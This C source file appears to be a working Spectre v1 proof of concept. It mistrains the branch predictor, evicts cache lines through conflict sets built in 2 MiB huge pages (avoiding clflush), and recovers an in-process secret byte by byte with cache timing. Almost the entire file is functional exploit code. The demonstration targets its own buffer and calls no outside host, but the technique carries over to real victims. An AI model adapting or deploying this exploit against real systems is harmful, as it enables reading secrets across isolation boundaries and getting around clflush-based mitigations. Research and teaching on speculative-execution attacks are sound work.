/*
 * spectre.c - Spectre v1 (bounds-check bypass) with Evict+Reload.
 *
 * Same attack as ../spectre-v1, but the cache is cleared by conflict
 * eviction instead of clflush: no clflush instruction is used at all.
 *
 * How the eviction works
 * ----------------------
 * A plain capacity sweep (touching a buffer much larger than the cache)
 * does not evict on this CPU: the replacement policy keeps old lines.
 * Real eviction sets need lines that map to the same cache set as the
 * target line. The cache set index comes from physical address bits
 * (bits 6..11 for L1, 6..15 for L2, 6..17 for L3), and physical page
 * numbers are not readable here. Huge pages solve that: inside a 2 MiB
 * huge page the low 21 address bits are the same in the virtual and the
 * physical address. So when the probe array and the eviction buffer both
 * live in 2 MiB-aligned huge pages, virtual offsets select cache sets
 * directly.
 *
 *   probe line i    : offset i * 4096 in the probe huge page
 *                     -> L1 set 0, L2/L3 index bits 6..17 = i & 63
 *   eviction lines  : per set group g, offsets g*4096 + k*256KiB for
 *                     k = 0 .. 8*EVICT_HUGE_PAGES-1, all with index g
 *
 * A 16-way L3 set needs more than 16 distinct lines to evict; the default
 * 32 MiB eviction region gives 128 distinct lines per set, which covers
 * L1 (8-way), L2 (8-way) and L3 (16-way) with a wide margin.
 *
 * `bound` sits at offset 0 of its own huge page, so it belongs to set
 * group 0 and is evicted together with the probe lines.
 *
 * Build: gcc -O2 -Wall -Wextra -march=native src/spectre.c -o build/spectre
 * Run:   ./build/spectre [trials] [threshold_cycles] [--csv file.csv]
 */
#define _GNU_SOURCE
#include "../../common/spectre.h"
#include <sys/mman.h>

#define DEFAULT_TRIALS 500

#define HUGE_SIZE        (2u * 1024u * 1024u)
#define EVICT_HUGE_PAGES 16u    /* 16 x 2 MiB = 32 MiB eviction region */

/* Probe array, bound and eviction buffer, each in its own huge page(s). */
static uint8_t *probe_array;    /* 2 MiB huge page, use the first 1 MiB */
static uint8_t *bound_page;     /* 2 MiB huge page, bound at offset 0 */
static uint8_t *evict_buf;      /* EVICT_HUGE_PAGES x 2 MiB */
static volatile size_t *bound;  /* = (volatile size_t *)bound_page */

/* --- The victim -------------------------------------------------------- */

__attribute__((noinline))
static void victim(size_t idx)
{
    if (idx < *bound) {
        sink = probe_array[(unsigned char)secret_buf[idx] * STRIDE];
    }
}

/* --- Huge-page allocation ---------------------------------------------- */

static void *alloc_huge(size_t size)
{
    const size_t align = HUGE_SIZE;
    uint8_t *raw = mmap(NULL, size + align, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (raw == MAP_FAILED)
        return NULL;

    uint8_t *base = (uint8_t *)(((uintptr_t)raw + align - 1) &
                                ~(uintptr_t)(align - 1));
    if (base > raw)
        munmap(raw, (size_t)(base - raw));
    size_t tail = (size_t)((raw + size + align) - (base + size));
    if (tail > 0)
        munmap(base + size, tail);

    if (madvise(base, size, MADV_HUGEPAGE) != 0)
        return NULL;
    /* Fault in one byte per 2 MiB page: each fault gets one huge page. */
    for (size_t i = 0; i < size; i += HUGE_SIZE)
        base[i] = 0;
    return base;
}

/* --- Cache eviction and timing helpers --------------------------------- */

/* Touch 8 * EVICT_HUGE_PAGES distinct lines in each of the 64 L3/L2 set
 * groups that the probe lines use (and in L1 set 0). This pushes every
 * probe line and `bound` out of L1, L2 and L3. */
static void evict_all(void)
{
    volatile uint8_t *p = evict_buf;
    const unsigned per_set = EVICT_HUGE_PAGES * 8u;

    for (unsigned g = 0; g < 64; g++) {
        unsigned base = g * STRIDE;
        for (unsigned k = 0; k < per_set; k++)
            (void)p[base + (size_t)k * (256u * 1024u)];
    }
}

static void calibrate_evict(uint64_t *hit_out, uint64_t *miss_out)
{
    const volatile uint8_t *p = &probe_array[0];
    const int rounds = 200;
    uint64_t hit_sum = 0, miss_sum = 0;

    for (int i = 0; i < rounds; i++) {
        (void)*p;                       /* load into cache */
        hit_sum += timed_read(p);       /* should be fast */
        evict_all();                    /* push it out of every cache level */
        _mm_mfence();
        miss_sum += timed_read(p);      /* should be slow */
    }
    *hit_out = hit_sum / rounds;
    *miss_out = miss_sum / rounds;
}

/* --- One attack attempt ----------------------------------------------- */

static void run_trial(size_t target, struct trial_result *out)
{
    /* 1. Mistrain: valid index, so the branch predictor says "in bounds". */
    for (int r = 0; r < TRAIN_ROUNDS; r++)
        victim(0);

    /* 2. Evict: conflict-evict every probe line and `bound` from L1/L2/L3.
     *    No clflush. `bound` is out of cache afterwards, so the check in
     *    the attack waits for DRAM, which widens the speculation window. */
    evict_all();
    _mm_mfence();

    /* 3. Attack: out-of-bounds index. The check mispredicts, the CPU
     *    speculatively executes the body and caches probe_array[secret]. */
    victim(target);
    _mm_mfence();

    /* 4. Reload in shuffled order and find the two fastest cache lines. */
    reload_top2(probe_array, out);
}

/* --- Main ------------------------------------------------------------- */

int main(int argc, char **argv)
{
    struct options opt;
    uint64_t hit, miss;

    parse_options(argc, argv, DEFAULT_TRIALS, &opt);
    pin_cpu0();

    probe_array = alloc_huge(HUGE_SIZE);
    bound_page = alloc_huge(HUGE_SIZE);
    evict_buf = alloc_huge((size_t)EVICT_HUGE_PAGES * HUGE_SIZE);
    if (probe_array == NULL || bound_page == NULL || evict_buf == NULL) {
        fprintf(stderr, "huge-page allocation failed\n");
        return 1;
    }
    bound = (volatile size_t *)bound_page;
    *bound = 1;

    /* Fault in every probe line before we time anything. */
    for (int i = 0; i < N_LINES; i++)
        probe_array[(size_t)i * STRIDE] = 0;

    calibrate_evict(&hit, &miss);
    opt.threshold = pick_threshold(opt.threshold, hit, miss);

    size_t len = strlen(secret_buf);
    FILE *csv = open_csv(opt.csv_path);

    printf("Spectre v1 PoC (bounds-check bypass, Evict+Reload)\n");
    printf("calibration : cached=%llu cycles, evicted=%llu cycles, threshold=%llu\n",
           (unsigned long long)hit, (unsigned long long)miss,
           (unsigned long long)opt.threshold);
    printf("eviction    : %u x 2 MiB huge pages, conflict sets, no clflush\n",
           EVICT_HUGE_PAGES);
    printf("attacking   : secret_buf[1..%zu], %d trials per byte\n",
           len - 1, opt.trials);
    if (csv != NULL)
        printf("csv         : %s\n", opt.csv_path);
    printf("\n");

    int correct = attack_secret(len, opt.trials, opt.threshold, csv, run_trial);
    if (csv != NULL)
        fclose(csv);

    return (correct == (int)(len - 1)) ? 0 : 1;
}
